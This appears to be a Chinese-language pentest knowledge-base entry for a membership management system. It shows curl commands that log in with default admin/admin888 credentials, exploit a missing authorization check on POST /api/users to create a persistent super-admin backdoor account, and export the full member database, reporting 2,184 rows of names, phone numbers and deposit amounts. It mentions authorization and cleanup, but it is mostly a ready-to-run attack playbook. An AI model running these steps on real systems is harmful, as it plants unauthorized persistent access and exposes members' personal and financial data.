# 裂变会员管理系统 V3 —— 持 admin 会话新建超级管理员（持久化入口）+ 新号全量导出
# 关联：kb#624（弱凭据 admin/admin888 入场，本文不重复）。本文是"拿到会话后如何固化入口"。

## 前置条件
- 已持有一个有效 admin 会话（如 kb#624：POST /api/login {"username":"admin","password":"admin888"}）。
- 端口为明文 HTTP（:8443），用 http://；本机代理若 fake-ip 劫持需 `--noproxy '*'`。
- 认证态是请求头 `x-session-id: <sessionId>`，不是 Cookie。
- 要有授权：新建管理员 = 写入持久化后门账号，务必在授权范围内做，并在收尾时清理（删除或 status=disabled）。

## 步骤 1：取 admin 会话
SID=$(curl -s -X POST "http://TARGET:8443/api/login" \
 -H 'Content-Type: application/json' \
 -d '{"username":"admin","password":"admin888"}' | sed -E 's/.*"sessionId":"([^"]+)".*/\1/')
echo "$SID"

## 步骤 2：无二次校验新建超级管理员（关键：role_id=1 + permissions=["*"]）
curl -s -i -X POST "http://TARGET:8443/api/users" \
 -H "x-session-id: $SID" \
 -H 'Content-Type: application/json' \
 -d '{"username":"qa_verify_1","password":"QaVerify!2026","role_id":1,"role":"admin","permissions":["*"],"status":"active"}'
# 成功判据：200 {"success":true}

## 步骤 3：确认落库的确实是超管角色
curl -s "http://TARGET:8443/api/users" -H "x-session-id: $SID"
# 判据：列表中出现新 id（实测 id=13），role_id=1，role_name="超级管理员"

## 步骤 4：新账号独立登录 → 持久化成立（与原会话无关）
curl -s -X POST "http://TARGET:8443/api/login" \
 -H 'Content-Type: application/json' \
 -d '{"username":"qa_verify_1","password":"QaVerify!2026"}'
# 判据：200 {"success":true,"sessionId":"<新>","user":{"id":13,"role":"admin","permissions":["*"]}}
# 注意：sessionId 必须与步骤 1 的 admin 会话不同，且能独立工作 → 证明是真实新会话而非回显旧会话。

## 步骤 5：用新账号会话验证同等权限（导出全量会员数据）
NSID=60213c73f70d171285c49afa1ccfe330 # 步骤 4 返回值
curl -s -o export.json -w '%{http_code} %{size_download}\n' \
 -X POST "http://TARGET:8443/api/export" -H "x-session-id: $NSID"
# 实测：200，1123160 字节；CSV 行数 rows=2184（会员姓名/手机/IDR 首存金额/等级）

## 步骤 6：审计留痕自查
curl -s "http://TARGET:8443/api/audit-logs" -H "x-session-id: $NSID"
# 应能看到 user_id=<新id> 的 create / import / update / export 记录 → 证明均为真实落库

## 为什么算漏洞（判据）
- POST /api/users 允许调用方直接指定 role_id / permissions，服务端不校验"调用者能否授予该角色"，也无二次认证/邮箱验证/数量上限 → 垂直越权。
- 新账号能独立 /api/login 并拿到 permissions:["*"]，且具备 /api/export 等全量数据权限 → 构成"离开原会话仍可长期进后台"的持久化入口。
- 审计日志有对应条目 → 非假回显。

## 失败常见原因
- 用 Cookie 传会话 → 必须 `x-session-id` 头。
- 用 https:// 打 8443 → 明文端口，握手失败，改 http://。
- 本机代理 fake-ip 劫持 → `--noproxy '*'` 或固定出口。
- 只传 role:"admin" 不传 role_id=1 → 部分实现以 role_id 为准，务必两者都传（实测该目标两者都接受）。
- 用户名已存在 → 换名；返回 success 但 GET /api/users 无新行 → 检查 status 字段、是否被服务端强制降权。
- 收尾：测试账号务必禁用/删除，避免留下未清理后门（合规要求）。
